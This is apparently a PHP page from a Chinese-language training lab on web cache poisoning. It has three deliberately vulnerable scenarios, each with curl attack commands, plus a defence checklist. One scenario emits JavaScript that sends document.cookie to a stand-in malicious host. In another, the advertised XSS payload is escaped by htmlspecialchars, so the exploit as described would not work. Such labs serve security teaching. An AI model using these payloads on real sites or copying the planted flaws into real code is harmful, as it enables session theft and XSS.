<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <title>🔀 Web缓存欺骗 - 靶场</title>
    <link rel="stylesheet" href="../assets/style.css">
</head>
<body>
<div class="container">
    <h1>🔀 Web缓存欺骗</h1>
    
    <div class="vuln-card">
        <h2>📖 漏洞原理</h2>
        <p>Web缓存欺骗（Web Cache Poisoning）通过操纵HTTP请求中的缓存键（Cache Key）或路径，诱导CDN/反向代理缓存服务器存储攻击者构造的恶意响应。</p>
        <p>当其他用户访问同一URL时，缓存服务器返回攻击者的恶意内容，实现会话劫持、XSS、钓鱼等攻击。</p>
    </div>

    <!-- 漏洞演示区 -->
    <div class="section">
        <h2>🧪 漏洞场景 1: X-Forwarded-Host 缓存投毒</h2>
        <div class="code-block">
            <p><strong>漏洞描述：</strong>服务器信任 X-Forwarded-Host 头来生成资源链接，缓存服务器未将该头部加入缓存键</p>
        </div>

<?php
session_start();
if (!isset($_SESSION['user_id'])) {
    $_SESSION['user_id'] = rand(10000,99999);
    $_SESSION['username'] = 'user_' . $_SESSION['user_id'];
    $_SESSION['role'] = 'user';
}

// ===== 漏洞1: X-Forwarded-Host 缓存投毒 =====
// 后端直接从请求头读取 X-Forwarded-Host 来生成资源 URL
// ⚠️ 缓存服务器不会将这个头作为缓存键的一部分
$host = $_SERVER['HTTP_HOST'] ?? 'localhost';
if (isset($_SERVER['HTTP_X_FORWARDED_HOST'])) {
    $host = $_SERVER['HTTP_X_FORWARDED_HOST'];
}

// 生成资源 URL - 攻击者可以通过 X-Forwarded-Host 注入
$css_url = "http://{$host}/assets/style.css";
$avatar_url = "http://{$host}/assets/avatar.png";
?>

        <p>欢迎你，<strong><?= htmlspecialchars($_SESSION['username']) ?></strong></p>
        <p>当前资源加载自：<code><?= htmlspecialchars($css_url) ?></code></p>
        
        <div class="exploit-box">
            <h3>💥 EXP 方法</h3>
            <pre>curl -H "X-Forwarded-Host: 恶意服务器.com" http://localhost:8080/webcache/
# 缓存服务器会缓存包含恶意链接的页面
# 后续用户访问时加载来自 恶意服务器.com 的 JS/CSS</pre>
        </div>

        <hr>

        <h2>🧪 漏洞场景 2: 路径规范化欺骗 (Path Traversal Cache)</h2>
        <div class="code-block">
            <p><strong>漏洞描述：</strong>缓存服务器将 /webcache/static.js 和 /webcache/static.js/invalid.css 视为不同路径</p>
        </div>

<?php
// ===== 漏洞2: 缓存路径欺骗 =====
// 根据脚本名判断是否返回静态资源
$script = $_SERVER['SCRIPT_NAME'] ?? '';
$request_uri = $_SERVER['REQUEST_URI'] ?? '';

// 如果看起来像静态文件请求，返回JS内容
// ⚠️ 漏洞：缓存服务器不会区分 /webcache/ 和 /webcache/nonexistent.css
if (strpos($request_uri, '.css') !== false || strpos($request_uri, '.js') !== false) {
    // 模拟攻击者注入的恶意JS
    if (strpos($request_uri, 'evil') !== false) {
        header('Content-Type: application/javascript');
        // 恶意JS - 窃取cookie
        echo "// 🚨 缓存投毒成功！\n";
        echo "document.write('<img src=\"http://恶意服务器.com/steal?c=' + document.cookie + '\">');\n";
        exit;
    }
    header('Content-Type: text/css');
    echo "/* 正常CSS内容 */\n";
    exit;
}
?>

        <div class="exploit-box">
            <h3>💥 EXP 方法</h3>
            <pre># 请求一个看起来像JS/CSS的路径，触发缓存
curl -I "http://靶场/webcache/evil.js"

# 缓存服务器认为这是静态资源，缓存下来
# 当用户访问 /webcache/evil.js 时，返回攻击者内容</pre>
        </div>

        <hr>

        <h2>🧪 漏洞场景 3: Cache Key 覆盖 (Header Manipulation)</h2>

<?php
// ===== 漏洞3: Cache Key 覆盖 =====
// 通过操纵未纳入缓存键的头部来注入内容
$custom_content = '';
if (isset($_SERVER['HTTP_X_CUSTOM_HEADER'])) {
    // ⚠️ 漏洞：未过滤直接输出
    $custom_content = $_SERVER['HTTP_X_CUSTOM_HEADER'];
}
?>

        <div>
            <p>自定义消息：<span style="color: #ffaa00;"><?= htmlspecialchars($custom_content) ?></span></p>
            <p><small>提示：通过 X-Custom-Header 注入，如果缓存服务器未将此头纳入缓存键，则一次投毒影响所有用户</small></p>
        </div>

        <div class="exploit-box">
            <h3>💥 EXP 方法</h3>
            <pre># 通过未纳入缓存键的头部注入XSS
curl -H "X-Custom-Header: &lt;script&gt;alert(1)&lt;/script&gt;" http://靶场/webcache/
# 缓存此响应后，所有访问此页面的用户都会执行XSS</pre>
        </div>
    </div>

    <div class="vuln-card" style="margin-top:30px;">
        <h2>🛡️ 防御措施</h2>
        <ul>
            <li>✅ 将所有可能影响响应的头部加入缓存键</li>
            <li>✅ 不要信任用户可控的头部（X-Forwarded-Host, X-Original-URL等）</li>
            <li>✅ 使用内容摘要（Content Digest）作为缓存键的一部分</li>
            <li>✅ 严格限制缓存范围，只缓存静态资源</li>
            <li>✅ 配置 Cache-Control: no-store 对动态页面</li>
        </ul>
    </div>

    <p><a href="../">← 返回首页</a></p>
</div>
</body>
</html>
